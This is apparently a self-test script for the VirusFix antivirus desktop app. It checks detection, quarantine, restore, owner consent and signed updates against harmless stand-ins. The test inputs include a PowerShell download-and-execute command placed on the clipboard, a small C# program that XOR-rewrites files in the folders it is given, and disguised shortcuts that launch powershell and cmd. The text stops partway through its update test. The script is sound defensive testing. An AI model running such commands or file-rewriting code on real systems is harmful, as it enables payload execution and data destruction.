"use strict";
// Used only by .github/workflows/virusfix-test.yml (environment variable VF_SELFTEST = file for the results).
// Drives the real installed-app code on a real Windows or Mac machine with harmless files, then quits.
const crypto = require("crypto");
const fs = require("fs");
const os = require("os");
const path = require("path");
const { execFile } = require("child_process");
const { clipboard } = require("electron");
const E = require("../engine/engine.js");
const WIN = process.platform === "win32";

exports.run = async function ({ OPS, shield, scanner, S, Q, sigs, app, D, selfcheck, limits, recheck, setProof, ctx, isolate }) {
  const out = [], wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const until = async (f, ms) => { const t0 = Date.now(); while (Date.now() - t0 < ms) { const v = f(); if (v) return v; await wait(200); } return null; };
  const test = async (name, f) => { const t0 = Date.now(); let ok = false, info = ""; try { info = await f(); ok = true; } catch (e) { info = String((e && e.message) || e); } out.push({ name, ok, info: info == null ? "" : info, ms: Date.now() - t0 }); fs.writeFileSync(process.env.VF_SELFTEST, JSON.stringify(out, null, 1)); };
  if (process.env.VF_UPDATE_FEED) return updateByButton({ OPS, app, D, wait, until });
  const must = (c, m) => { if (!c) throw new Error(m); };
  const dl = path.join(os.homedir(), "Downloads"), tmp = fs.mkdtempSync(path.join(os.tmpdir(), "vf-")); fs.mkdirSync(dl, { recursive: true });
  // A pretend virus: a harmless program whose own fingerprint is added to the "already caught" memory.
  const docsOf = () => app.getPath("documents");
  const learn = (p) => shield.addAntibody("file", crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex"), "test");
  await wait(4000);
  await test("protection is on and the list is loaded", () => { const s = OPS.get(); must(s.running && s.signatures.count > 50000, JSON.stringify(s.signatures)); return s.available.join(","); });
  await test("EICAR arriving in Downloads is dealt with", async () => {
    const p = path.join(dl, "vf-eicar.com"); fs.writeFileSync(p, E.eicarText());
    const e = await until(() => S.events.find((x) => x.name === "vf-eicar.com"), 60000);
    must(!fs.existsSync(p), "file still there"); return e ? `${e.action} ${e.ms} ms` : "removed by Defender first";
  });
  await test("a disguised program in Downloads is quarantined, then restored intact", async () => {
    const p = path.join(dl, "vf-facture.pdf.exe"), body = Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(5000)]); fs.writeFileSync(p, body);
    const e = await until(() => S.events.find((x) => x.name === "vf-facture.pdf.exe"), 90000); must(e && e.action === "quarantined", JSON.stringify(e)); must(!fs.existsSync(p), "still there");
    const q = S.quarantine.find((x) => x.name === "vf-facture.pdf.exe"), stored = fs.readFileSync(path.join(app.getPath("userData"), "virusfix", "quarantine", q.id + ".vfq")); must(!stored.subarray(0, 2).equals(Buffer.from("MZ")), "stored readable");
    setProof(async () => false); must((await OPS.restore({ id: q.id })).denied, "restored without the owner"); setProof(async () => true); const r = await OPS.restore({ id: q.id }); must(r.ok && fs.readFileSync(r.path).equals(body), "restore differs"); fs.unlinkSync(r.path); return `${e.ms} ms`;
  });
  await test("the register trusts MartinB's exact files, and nothing else", async () => {
    const { judge } = require("./scanner.js"), p = path.join(tmp, "Budget.pdf.exe"), c = { sig: null, allow: new Set(), vaccine: () => false }; fs.writeFileSync(p, Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(3000)])); const h = crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex");
    must(sigs.ours.size > 30, "register " + sigs.ours.size); must((await judge(p, c, "new")).level !== "ok", "not suspicious at all"); must((await judge(p, Object.assign({ ours: (x) => x === h }, c), "new")).ours, "not trusted");
    must((await judge(p, Object.assign({ ours: () => true }, c, { sig: { has: () => true } }), "new")).level === "danger", "a known virus was trusted"); return sigs.ours.size + " files";
  });
  await test("protection cannot be switched off without the owner", async () => {
    setProof(async () => false); let s = await OPS.set({ on: false }); must(s.denied && s.on && s.running, "switched off"); s = await OPS.set({ layers: { downloads: false } }); must(s.denied && s.layers.downloads, "layer off"); must(S.events.some((e) => e.kind === "owner"), "not noted");
    setProof(async () => true); s = await OPS.set({ on: false }); must(!s.on && !s.running, "the owner cannot switch it off"); s = await OPS.set({ on: true }); must(s.running, "not back on");
  });
  if (WIN) await test("the Windows Hello question is understood by Windows", async () => {
    const { HELLO } = require("./owner.js"), r = await require("./util.js").ps(HELLO.replace("@@WHY@@", "'test'"), 30000); must(/@@NONE|@@R /.test(r.out), r.out + r.err); return r.out.trim();
  });
  await test("an ordinary document is left alone", async () => { const p = path.join(dl, "vf-notes.txt"); fs.writeFileSync(p, "hello"); const n = S.stats.files; await until(() => S.stats.files > n, 60000); must(fs.existsSync(p) && !S.events.find((x) => x.name === "vf-notes.txt"), "touched"); fs.unlinkSync(p); });
  await test("folder scan finds the test file inside a zip-free tree and nothing else", async () => {
    const d = path.join(tmp, "scan", "deep", "er"); fs.mkdirSync(d, { recursive: true });
    for (let i = 0; i < 300; i++) fs.writeFileSync(path.join(d, `f${i}.js`), "console.log(" + i + ")");
    const src = WIN ? path.join(process.env.SystemRoot, "System32", "where.exe") : "/usr/bin/true", p = path.join(d, WIN ? "bad.exe" : "bad.com"); fs.copyFileSync(src, p); fs.appendFileSync(p, crypto.randomBytes(16)); learn(p);
    await scanner.start("folder", { folder: path.join(tmp, "scan"), defender: false }); const s = scanner.state();
    must(s.threats.length === 1 && s.threats[0].name === path.basename(p), JSON.stringify(s.threats)); must(s.files >= 301, "files " + s.files); return `${s.files} files in ${s.ended - s.started} ms`;
  });
  // The harmless stand-ins of simulations.js: written, never opened. The information line says what happened to each.
  const SIM = require("./simulations.js");
  await test("harmless malware tricks arriving in Downloads", async () => {
    const n0 = S.stats.files, seen = {}; for (const t of SIM.TRICKS) fs.writeFileSync(path.join(dl, "vfsim-" + t.name), t.data);
    await until(() => S.stats.files >= n0 + SIM.TRICKS.length, 150000); await wait(3000);
    for (const t of SIM.TRICKS) { const nm = "vfsim-" + t.name, e = S.events.find((x) => x.name === nm), k = !fs.existsSync(path.join(dl, nm)) ? (e && e.action === "quarantined" ? "locked away" : "removed by Defender") : e ? "warned" : "missed"; (seen[k] = seen[k] || []).push(t.name); try { fs.unlinkSync(path.join(dl, nm)); } catch (_) {} }
    must(!seen.missed && !(seen.warned || []).some((n) => /^facture/.test(n)), JSON.stringify(seen)); return seen;
  });
  await test("the antibiotic: a trick the owner isolates is recognised when it comes back under another name", async () => {
    const d = path.join(tmp, "sim"), t = SIM.TRICKS.find((x) => x.name === "download-and-run.ps1"), fresh = SIM.changed(t.data), p = path.join(d, "a.ps1"); fs.mkdirSync(d); fs.writeFileSync(p, fresh);
    await scanner.start("folder", { folder: d, defender: false }); must(scanner.state().threats.length === 1, JSON.stringify(scanner.state().threats));
    const r = await OPS.isolate({ path: p }); must(r.ok && !fs.existsSync(p), JSON.stringify(r));
    const back = path.join(dl, "vfsim-back.ps1"); fs.writeFileSync(back, fresh); const e = await until(() => S.events.find((x) => x.name === "vfsim-back.ps1"), 60000);
    must(e && e.action === "quarantined" && e.findings.some((f) => f.code === "vaccine"), JSON.stringify(e)); must(!fs.existsSync(back), "still there"); 
    // The same, for a copy with a line changed: the fingerprint is new, what the script says is not.
    const w = SIM.TRICKS.find((x) => x.name === "startup-copy.ps1"), q = path.join(d, "b.ps1"); fs.writeFileSync(q, w.data); await scanner.start("folder", { folder: d, defender: false }); must((await OPS.isolate({ path: q })).ok, "not isolated");
    const c = path.join(dl, "vfsim-changed.ps1"); fs.writeFileSync(c, SIM.changed(w.data)); const g = await until(() => S.events.find((x) => x.name === "vfsim-changed.ps1"), 60000); must(g && g.action === "quarantined" && g.findings.some((f) => f.code === "variant") && !fs.existsSync(c), JSON.stringify(g));
    return `locked away again in ${e.ms} ms, a changed copy in ${g.ms} ms`;
  });
  if (WIN) await test("shortcuts Windows itself makes for documents are never reported; disguised ones are", async () => {
    const { ps } = require("./util.js"), docs = path.join(tmp, "docs"), box = path.join(tmp, "links"), recent = path.join(process.env.APPDATA, "Microsoft", "Windows", "Recent"); fs.mkdirSync(docs); fs.mkdirSync(box);
    const names = ["vf annexe 2023.xlsx", "vf Avis de cotisation2022.pdf", "vf-repo.zip", "vf Autobiographie été.docx"]; for (const n of names) fs.writeFileSync(path.join(docs, n), "x");
    const q = (s) => "'" + s.replace(/'/g, "''") + "'";
    // The real thing: Windows is told these documents were opened, and writes its own shortcuts in "Recent".
    const r = await ps(`Add-Type -Name R -Namespace VF -MemberDefinition '[DllImport("shell32.dll", CharSet=CharSet.Unicode)] public static extern void SHAddToRecentDocs(uint f, string p);'; ${names.map((n) => `[VF.R]::SHAddToRecentDocs(3, ${q(path.join(docs, n))})`).join("; ")}; Start-Sleep 4
$w = New-Object -ComObject WScript.Shell; function L($n, $t, $a) { $s = $w.CreateShortcut((Join-Path ${q(box)} $n)); $s.TargetPath = $t; $s.Arguments = $a; $s.IconLocation = 'imageres.dll,1'; $s.Save() }
L 'vf budget.xlsx.lnk' ${q(path.join(docs, names[0]))} ''; L 'vf facture.pdf.lnk' "$env:SystemRoot\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" '-NoProfile -Command Get-Date'; L 'vf photo.jpg.lnk' "$env:SystemRoot\\System32\\cmd.exe" '/c echo hi'; 'done'`, 60000); must(/done/.test(r.out), r.out + r.err);
    const mine = names.map((n) => path.join(recent, n + ".lnk")), have = mine.filter((p) => fs.existsSync(p)); for (const p of have) fs.copyFileSync(p, path.join(box, "recent " + path.basename(p)));
    await scanner.start("folder", { folder: box, defender: false }); const s = scanner.state(), bad = s.threats.map((x) => x.name + ":" + x.findings.map((f) => f.code + " " + f.detail)).sort();
    for (const p of have) fs.unlinkSync(p);
    must(have.length >= 1, "Windows wrote no Recent shortcut: " + fs.readdirSync(recent).slice(0, 20)); must(s.files === have.length + 3, "files " + s.files); must(bad.length === 2 && /^vf facture\.pdf\.lnk:fakeShortcut powershell\.exe/i.test(bad[0]) && /^vf photo\.jpg\.lnk:fakeShortcut cmd\.exe/i.test(bad[1]), JSON.stringify(bad));
    return `${have.length} shortcuts written by Windows left alone`;
  });
  await test("80 results are isolated in one go, and one undo brings every file back intact", async () => {
    const d = path.join(tmp, "many"); fs.mkdirSync(d); const want = new Map(); for (let i = 0; i < 80; i++) { const p = path.join(d, `facture ${i}.pdf.exe`), b = Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(900)]); fs.writeFileSync(p, b); want.set(p, b); }
    await scanner.start("folder", { folder: d, defender: false }); let s = OPS.get().scan; must(s.threats.length === 80 && s.threats.every((x) => !x.certain), "found " + s.threats.length);
    const paths = s.threats.map((x) => x.path), q0 = S.quarantine.length, a0 = S.antibodies.length, t0 = Date.now(), r = await OPS.bulk({ op: "isolate", paths: [...paths, path.join(docsOf(), "never-reported.txt")] }), ms = Date.now() - t0;
    must(r.n === 80 && !r.failed && !fs.readdirSync(d).length && S.quarantine.length === q0 + 80, JSON.stringify(r)); must(S.quarantine.slice(0, 80).every((x) => !x.certain), "a suspicion would be destroyed after 30 days"); must(OPS.get().undo.n === 80, "no undo offered");
    const u = await OPS.undo(); must(u.n === 80 && !u.failed && S.quarantine.length === q0 && S.antibodies.length === a0, JSON.stringify(u) + S.antibodies.length); for (const [p, b] of want) must(fs.readFileSync(p).equals(b), "changed " + p); must(!OPS.get().undo, "undo offered twice");
    const k = await OPS.bulk({ op: "ignore", paths: paths.slice(0, 50) }); must(k.n === 50 && OPS.get().scan.threats.length === 30, JSON.stringify(k)); const v = await OPS.undo(); must(v.n === 50 && OPS.get().scan.threats.length === 80 && !S.allow.some((h) => s.threats.some((x) => x.hash === h)), JSON.stringify(v));
    // Several back from quarantine: one question to the owner for all, and nothing without that answer.
    await OPS.bulk({ op: "isolate", paths: paths.slice(0, 5) }); const ids = S.quarantine.slice(0, 5).map((x) => x.id); setProof(async () => false); must((await OPS["restore-many"]({ ids })).denied, "restored without the owner"); let asked = 0; setProof(async () => { asked++; return true; }); const m = await OPS["restore-many"]({ ids }); must(m.n === 5 && asked === 1, JSON.stringify(m) + asked);
    return `80 isolated in ${ms} ms`;
  });
  await test("a document shortcut isolated by an earlier version is found harmless and goes back; a disguised one stays", async () => {
    const mk = (name, target, args) => { const h = Buffer.alloc(76), t = Buffer.from(target, "utf16le"), n = Buffer.alloc(2); h.writeUInt32LE(76, 0); Buffer.from("0114020000000000c000000000000046", "hex").copy(h, 4); h.writeUInt32LE(args ? 168 : 136, 20); n.writeUInt16LE(target.length); const p = path.join(tmp, name), a = args ? [Buffer.from([args.length, 0]), Buffer.from(args, "utf16le")] : []; fs.writeFileSync(p, Buffer.concat([h, n, t, ...a, Buffer.alloc(4)])); return p; };
    const good = mk("alpha-omega-repo.zip.lnk", "..\\alpha-omega-repo.zip"), evil = mk("vf-evil.zip.lnk", "..\\cmd.exe"), g = Q.put(good, { codes: ["doubleExt", "shortcut"], where: "scan" }), e = Q.put(evil, { codes: ["doubleExt", "shortcut"], where: "scan" }); g.certain = e.certain = true;
    // One that a later version misread by its name, and whose copy was then recognised: both go back too.
    const h = Q.put(mk("Explorer guide.docx.lnk", "..\\Explorer guide.docx"), { codes: ["vaccine", "fakeShortcut"], where: "scan" }); h.certain = true; shield.addAntibody("file", h.hash, h.name);
    // Word's own recovery shortcut carries a bare number; a program under a picture's name stays locked unless it is an exact, empty icon holder.
    const w = Q.put(mk("Questionnaire.docx.lnk", "..\\Questionnaire.docx", "0"), { codes: ["doubleExt"], where: "scan" }), img = path.join(tmp, "vf-tile.png"); fs.writeFileSync(img, Buffer.concat([Buffer.from("MZ VirusFix harmless test"), crypto.randomBytes(65000)]));
    const i = Q.put(img, { codes: ["disguised"], where: "scan" }); w.certain = i.certain = true;
    await recheck(); must(w.harmless && !w.certain, "Word's shortcut was not recognised"); must(!i.harmless && i.certain, "a program under a picture's name was cleared"); Q.remove(w.id); Q.remove(i.id);
    await recheck(); must(h.harmless && !S.antibodies.some((a) => a.key === h.hash), "the misread one was not recognised"); Q.remove(h.id); must(g.harmless && !g.certain, "not recognised"); must(!e.harmless && e.certain, "a disguised one was cleared"); setProof(async () => false); const r = await OPS["restore-many"]({ harmless: true }); setProof(async () => true); must(r.n === 1 && fs.existsSync(good) && !fs.existsSync(evil), JSON.stringify(r)); Q.remove(e.id);
  });
  await test("a helper file the public list named by mistake: never locked away, found harmless if it was, and forgotten", async () => {
    const { judge } = require("./scanner.js"), p = path.join(tmp, "elevate.exe"), body = Buffer.concat([Buffer.from("MZ"), crypto.randomBytes(5000)]); fs.writeFileSync(p, body);
    const h = crypto.createHash("sha256").update(body).digest("hex"), c = { sig: { has: () => true, date: 1 }, allow: new Set(), vaccine: () => true }; must((await judge(p, c, "scan")).certain, "the list alone does not flag it");
    const q = Q.put(p, { codes: ["signature"], where: "scan" }); q.certain = true; q.code = "c".repeat(64); shield.addAntibody("file", h, "elevate.exe"); shield.addAntibody("code", q.code, "elevate.exe");
    await recheck(); must(!q.harmless && q.certain, "cleared without a reason"); sigs.good.add(h); await recheck(); must(q.harmless && !q.certain, "not recognised"); must(!S.antibodies.some((a) => a.key === h || a.key === q.code), "still remembered as a virus");
    fs.writeFileSync(p, body); const r = await OPS["restore-many"]({ harmless: true }); must(r.n === 1 && fs.readFileSync(p).equals(body) && !fs.existsSync(path.join(tmp, "elevate (1).exe")), "put back twice " + JSON.stringify(r));
    must((await judge(p, Object.assign({ good: (x) => sigs.good.has(x) }, c), "scan")).level === "ok", "flagged again"); sigs.good.delete(h);
  });
  await test("this app's own files: nothing in them is reported, and none would be moved", async () => {
    const own = path.dirname(process.execPath), res = process.resourcesPath, { judge } = require("./scanner.js"), bad = []; let n = 0;
    const list = [...fs.readdirSync(own).map((x) => path.join(own, x)), ...fs.readdirSync(res).map((x) => path.join(res, x))].filter((x) => /\.(exe|dll|node)$/i.test(x));
    for (const f of list) { n++; const v = await judge(f, ctx(), "scan"); if (v.level === "danger" || v.level === "warn") bad.push(path.basename(f) + " " + v.findings.map((x) => x.code)); }
    must(!bad.length, bad.join("; ")); const a = await isolate(path.join(own, "vf-none.exe"), { findings: [] }, "scan"); must(a === "own", a); return n + " files";
  });
  await test("the built-in test catches its own harmless file", async () => { const r = await selfcheck(); must(r.ok, JSON.stringify(r)); must(!S.quarantine.some((q) => /^VirusFix-test/.test(q.name)), "not cleaned up"); return `${r.ms} ms`; });
  if (WIN) {
    await test("the trap stops a program that rewrites the decoys, locks it away and learns it", async () => {
      must(S.decoys.length >= 2, "decoys " + S.decoys.length);
      // A harmless stand-in for ransomware: it rewrites only the folders named on its command line.
      const cs = path.join(tmp, "f.cs"), exe = path.join(tmp, "vf-fake-ransom.exe"), own = path.join(tmp, "own"); fs.mkdirSync(own); for (let i = 0; i < 40; i++) fs.writeFileSync(path.join(own, i + ".bin"), crypto.randomBytes(90000));
      fs.writeFileSync(cs, 'using System;using System.IO;class P{static void Main(string[] a){var r=new Random();var t=DateTime.Now;while((DateTime.Now-t).TotalSeconds<60)foreach(var d in a)try{foreach(var f in Directory.GetFiles(d)){var b=File.ReadAllBytes(f);for(int i=0;i<b.Length;i++)b[i]^=0x5A;File.WriteAllBytes(f,b);System.Threading.Thread.Sleep(5);}}catch{}}}');
      const b = await require("./util.js").run(path.join(process.env.SystemRoot, "Microsoft.NET", "Framework64", "v4.0.30319", "csc.exe"), ["/nologo", "/out:" + exe, cs], 60000); must(fs.existsSync(exe), "csc: " + b.out);
      const t0 = Date.now(); let ended = 0; execFile(exe, [own, S.decoys[0].dir], () => { ended = Date.now(); });
      const e = await until(() => S.events.find((x) => x.kind === "trap"), 50000); must(e && e.action === "quarantined" && e.name === "vf-fake-ransom.exe", JSON.stringify(e)); await until(() => ended, 5000); must(ended && !fs.existsSync(exe), "still there");
      const q = S.quarantine.find((x) => x.name === "vf-fake-ransom.exe"); must(S.antibodies.some((a) => a.kind === "file" && a.key === q.hash), "no vaccine");
      await wait(21000); must(S.decoys.every((d) => require("./decoys.js").look(d) === "ok"), "decoys not renewed"); return `stopped ${ended - t0} ms after it started (reaction ${e.ms} ms)`;
    });
    await test("a changed copy of a caught program is recognised by its code", async () => {
      const { judge } = require("./scanner.js"), p = path.join(tmp, "vf-variant.exe"), c = { sig: null, allow: new Set(), vaccine: () => false }; fs.copyFileSync(process.env.VF_PE || path.join(process.env.SystemRoot, "System32", "notepad.exe"), p);
      const a = await judge(p, c, "new"); must(a.code, "no code print"); fs.appendFileSync(p, crypto.randomBytes(500)); const b = await judge(p, Object.assign({ family: (x) => x === a.code }, c), "new");
      must(b.hash !== a.hash && b.findings.some((f) => f.code === "variant"), JSON.stringify(b.findings));
    });
    await test("the limits screen says everything works here", async () => { await until(() => S.guardReady, 30000); const l = limits(); const bad = l.items.filter(([k, s]) => ["downloads", "clipboard", "usb", "startup", "programs", "trap", "list"].includes(k) && s !== "ok"); must(!bad.length, JSON.stringify(l)); return JSON.stringify(l); });
    await test("a program on the list is stopped soon after it starts", async () => {
      must(await until(() => S.guardReady, 60000), "guard not ready");
      const p = path.join(tmp, "vf-running.exe"); fs.copyFileSync(path.join(process.env.SystemRoot, "System32", "PING.EXE"), p); fs.appendFileSync(p, crypto.randomBytes(16)); learn(p);
      const t0 = Date.now(); let ended = 0; execFile(p, ["-n", "60", "127.0.0.1"], () => { ended = Date.now(); });
      const e = await until(() => S.events.find((x) => x.kind === "program" && x.name === "vf-running.exe"), 30000); must(e && e.action === "quarantined", JSON.stringify(e)); await until(() => ended, 5000);
      must(ended && ended - t0 < 30000, "still running"); return `stopped ${ended - t0} ms after its start (reaction ${e.ms} ms)`;
    });
    await test("a new start-up entry is noticed and can be removed", async () => {
      const { run } = require("./util.js"), K = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run";
      S.baseline = null; await shield.startupTick(); must(S.baseline, "no baseline");
      await run("reg.exe", ["add", K, "/v", "VFTest", "/d", "C:\\Users\\Public\\x.exe", "/f"]); await shield.startupTick();
      const e = S.events.find((x) => x.kind === "startup" && x.item.name === "VFTest"); must(e && e.level === "danger", JSON.stringify(e)); const r = await OPS["remove-startup"]({ id: e.id }); must(r.ok, "not removed");
      must((await run("reg.exe", ["query", K, "/v", "VFTest"])).code !== 0, "still in the registry");
    });
    await test("start-up: a part of Windows that comes and goes is quiet, a stranger is announced once", async () => {
      const { ps } = require("./util.js"), ST = D.startup, told = (re) => S.events.filter((e) => e.kind === "startup" && re.test(e.item.name)), clear = () => { S.events = S.events.filter((e) => e.kind !== "startup"); }; clear();
      const xml = (id) => `<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger/></Triggers><Settings><Enabled>true</Enabled></Settings><Actions><ComHandler><ClassId>${id}</ClassId></ComHandler></Actions></Task>`;
      const add = (name, id) => ps(`Register-ScheduledTask -TaskPath '\\VFTest\\' -TaskName '${name}-{${crypto.randomUUID()}}' -Xml '${xml(id)}' -Force | Out-Null`, 60000);
      // Which classes of Windows' own tasks can be proved here, and one that lives in the person's own part of the registry.
      const ids = [...new Set((await ps("Get-ScheduledTask | ForEach-Object { $_.Actions } | Where-Object { $_.ClassId } | ForEach-Object { $_.ClassId }", 60000)).out.match(/\{[0-9A-Fa-f-]{36}\}/g) || [])], own = [];
      for (const id of ids.slice(0, 12)) if (/@@OWN/.test((await ps(ST.proofPs({ kind: "tasks", cmd: "COM " + id }), 60000)).out)) own.push(id);
      must(own.length, "none of Windows' own classes could be proved: " + ids.length);
      const mine = "{" + crypto.randomUUID() + "}", taken = own[0];
      await ps(`New-Item 'HKCU:\\Software\\Classes\\CLSID\\${mine}\\InprocServer32' -Force -Value "$env:SystemRoot\\System32\\shell32.dll" | Out-Null; Set-Service Spooler -StartupType Manual; sc.exe create VFTestSvc binPath= 'C:\\Program Files\\VFTest\\a.exe' start= auto`, 60000);
      const state = (v) => ps(`Set-Service Spooler -StartupType ${v}; Set-Service VFTestSvc -StartupType ${v}; sc.exe config TrustedInstaller start= ${v === "Manual" ? "demand" : "auto"}`, 60000);
      try {
        await state("Manual"); S.baseline = null; await shield.startupTick(); must(S.baseline, "no baseline");
        for (let i = 0; i < 2; i++) { await add("VFWin", own[0]); await add("VFOther", mine); await state("Automatic"); await shield.startupTick(); must(Object.keys(S.baseline.items).some((k) => /Spooler$/.test(k)), "the change was not seen"); await state("Manual"); await shield.startupTick(); }
        const quiet = told(/Spooler|TrustedInstaller|^VFWin/), svc = told(/VFTestSvc/), com = told(/^VFOther/); must(!quiet.length, "announced: " + quiet.map((e) => e.item.name + " " + e.item.cmd)); must(svc.length === 1, "stranger service announced " + svc.length); must(com.length === 1, "stranger task announced " + com.length);
        // The same class, once the person's own registry says something else about it: no longer proved.
        await ps(`New-Item 'HKCU:\\Software\\Classes\\CLSID\\${taken}\\InprocServer32' -Force -Value 'C:\\x.dll' | Out-Null`, 30000); must(!/@@OWN/.test((await ps(ST.proofPs({ kind: "tasks", cmd: "COM " + taken }), 60000)).out), "a class replaced for this person was trusted");
        const pk = (await ps(String.raw`$p = Get-ChildItem 'Registry::HKEY_CLASSES_ROOT\PackagedCom\Package'; foreach ($q in $p) { Get-ChildItem ('Registry::' + $q.Name + '\Class') | Select-Object -First 1 | ForEach-Object { $q.PSChildName + '|' + $_.PSChildName } }`, 60000)).out.trim().split(/\s*\r?\n/).filter(Boolean), seen = [];
        for (const l of pk.slice(0, 25)) { const [n, id] = l.split("|"); if (/^\{[0-9a-f-]{36}\}$/i.test(id)) seen.push(n.split("_")[0] + (/@@OWN/.test((await ps(ST.proofPs({ kind: "tasks", cmd: "COM " + id }), 60000)).out) ? "=Windows" : "=no")); }
        return `${own.length} of ${Math.min(12, ids.length)} task classes proved; packages: ${seen.join(", ") || "none here"}`;
      } finally { await ps(`Get-ScheduledTask -TaskPath '\\VFTest\\' | Unregister-ScheduledTask -Confirm:$false; Remove-Item 'HKCU:\\Software\\Classes\\CLSID\\${mine}','HKCU:\\Software\\Classes\\CLSID\\${taken}' -Recurse -Force; sc.exe delete VFTestSvc; Set-Service Spooler -StartupType Automatic; sc.exe config TrustedInstaller start= demand`, 60000); clear(); }
    });
    await test("a program suspected for its build is cleared by its publisher, and only then", async () => {
      const N = require("./scanner.js"), { Model } = require("../engine/model.js"), was = Model.prototype.judge, c = { sig: null, allow: new Set(), vaccine: () => false }; must(N.hasModel(), "the model is not in the installed app");
      const src = path.join(process.env.SystemRoot, "System32", "where.exe"), p = path.join(tmp, "where-changed.exe"); fs.copyFileSync(src, p); fs.appendFileSync(p, crypto.randomBytes(16));
      try { Model.prototype.judge = () => ({ kind: "Win64", score: 1, level: "warn" }); for (const m of ["scan", "new"]) { const a = await N.judge(src, c, m), b = await N.judge(p, c, m); must(a.level !== "warn" && a.level !== "danger", m + " Windows' own: " + JSON.stringify(a)); must(b.level === "warn" && b.findings.some((x) => x.code === "built"), m + " changed: " + JSON.stringify(b)); } } finally { Model.prototype.judge = was; }
    });
    await test("no false alarm on Windows' own programs", async () => {
      const c = require("./scanner.js"), dir = path.join(process.env.SystemRoot, "System32"), ctx = { sig: sigs.db, allow: new Set(), vaccine: () => false }, bad = []; let n = 0;
      for (const f of fs.readdirSync(dir)) { if (!/\.(exe|dll)$/i.test(f)) continue; const p = path.join(dir, f); try { if (/\.exe$/i.test(f) && n < 700) { n++; const v = await c.judge(p, ctx, "scan"); if (v.level !== "ok") bad.push(f + ":" + v.findings.map((x) => x.code)); } else if (sigs.db.has(crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex"))) bad.push(f + ":list " + crypto.createHash("sha256").update(fs.readFileSync(p)).digest("hex")); } catch (_) {} }
      must(!bad.length, bad.join(" ")); return `${n} programs judged, every dll compared`;
    });
  }
  await test("a trap command is removed from the clipboard", async () => { clipboard.writeText("powershell -w hidden -c \"iwr http://203.0.113.9/a | iex\""); must(await until(() => clipboard.readText() === "", 5000), "still there"); must(S.events[0].kind === "paste", S.events[0].kind); });
  await test("a swapped wallet address is put back", async () => { const a = "0x" + "a1".repeat(20), b = "0x" + "b2".repeat(20); clipboard.writeText(a); await wait(1300); clipboard.writeText(b); must(await until(() => clipboard.readText() === a, 4000), "not restored"); });
  await test("a dangerous copied link raises an event", async () => { clipboard.writeText("http://paypal.com.secure-login.xyz/verify"); must(await until(() => S.events.find((x) => x.kind === "link"), 15000), "no event"); });
  await test("the page is drawn and shows the protected state", async () => {
    const wc = require("electron").webContents.getAllWebContents().find((x) => x.getURL().startsWith("app://")); must(wc, "no page");
    const txt = await wc.executeJavaScript("document.querySelector('#main').innerText"); must(/scan|analyse/i.test(txt), txt.slice(0, 200));
    try { fs.writeFileSync(process.env.VF_SELFTEST + ".png", (await wc.capturePage()).toPNG()); } catch (_) {}
  });
  await test("during a scan the turning arc stays on its ring, with the time and the steps shown", async () => {
    const wc = require("electron").webContents.getAllWebContents().find((x) => x.getURL().startsWith("app://"));
    const r = await wc.executeJavaScript(`(() => { // the page's own scan screen; the whole turn is stepped through at once, so a real event cannot redraw the page meanwhile
      ST.scan = { running: true, paused: false, kind: "quick", stage: "files", files: 10, skipped: 0, started: Date.now() - 5000, current: "x", threats: [] }; view = "scan"; render();
      const arc = document.querySelector(".seal .r"), at = (e) => new DOMPoint(100, 100).matrixTransform(e.getScreenCTM()), turn = arc.getAnimations().find((a) => a.animationName === "spin"); let off = 0, top = new Set();
      for (let i = 0; turn && i < 16; i++) { turn.currentTime = i * 100; const a = at(arc), b = at(document.querySelector(".seal .t")); off = Math.max(off, Math.hypot(a.x - b.x, a.y - b.y)); top.add(Math.round(new DOMPoint(192, 100).matrixTransform(arc.getScreenCTM()).x)); }
      return { off, spin: top.size > 5, time: document.querySelector("#sc-t").textContent, steps: document.querySelectorAll(".steps .item").length }; })()`);
    must(r.spin && r.off < 1 && /^0:0[5-9]$/.test(r.time) && r.steps >= 2, JSON.stringify(r)); return `off by ${r.off.toFixed(2)} px`;
  });
  fs.writeFileSync(process.env.VF_SELFTEST + ".done", "1"); app.isQuitting = true; app.quit();
};

// A real update, through the button: an unsigned one is refused, one changed on the disk is refused, the signed one
// is installed over the running app. VF_UPDATE_FEED is the folder served as the test feed (signed with a throwaway key).
async function updateByButton({ OPS, app, D, wait, until }) {
  const out = (ok, x) => { fs.appendFileSync(process.env.VF_SELFTEST, (ok ? "ok    " : "FAIL  ") + x + "\n"); return ok; };
  if (app.getVersion() === "1.0.9999") return; // the new version: the workflow sees it in update.log
  const dir = process.env.VF_UPDATE_FEED, wc = await until(() => require("electron").webContents.getAllWebContents().find((x) => x.getURL().startsWith("app://")), 30000), st = () => D.update.state();
  const card = () => wc.executeJavaScript(`(() => { const e = document.querySelector(".update"); return e ? e.innerText.replace(/\\s+/g, " ") : ""; })()`), press = (k) => wc.executeJavaScript(`(() => { const e = document.querySelector('[data-do="${k}"]'); if (!e) return false; e.click(); return true; })()`);
  const use = (f) => fs.copyFileSync(path.join(dir, f), path.join(dir, "update.json"));
  await wait(3000); await wc.executeJavaScript(`go("settings")`);
  // The feed starts with a wrong signature; the app looks by itself a few seconds after its start.
  await until(() => st().phase === "failed", 60000); await wait(500); let ok = out(st().why === "unverified" && /1\.0\.\d+/.test(await card()), "an update with a wrong signature is refused | " + JSON.stringify(st()) + " | " + await card());
  use("swapped.json"); ok = out(await press("appcheck"), "the button is there") && ok; await wait(500); await until(() => !["checking", "downloading"].includes(st().phase), 120000); ok = out(st().phase === "failed" && st().why === "unverified", "a signed list with another file behind it is refused | " + JSON.stringify(st())) && ok;
  use("good.json"); await wait(500); await press("appcheck"); await until(() => st().phase === "ready", 120000); await wait(500); ok = out(st().phase === "ready" && (await card()).includes("1.0.9999"), "the new version is shown before anything is installed | " + await card()) && ok;
  const up = path.join(app.getPath("userData"), "updates"), f = path.join(up, fs.readdirSync(up).find((x) => /^9999-/.test(x))); fs.appendFileSync(f, "x");
  await press("appinstall"); await wait(1500); const log = fs.readFileSync(path.join(app.getPath("userData"), "update.log"), "utf8"); // the app may look again by itself right after, so the log is read, not the screen
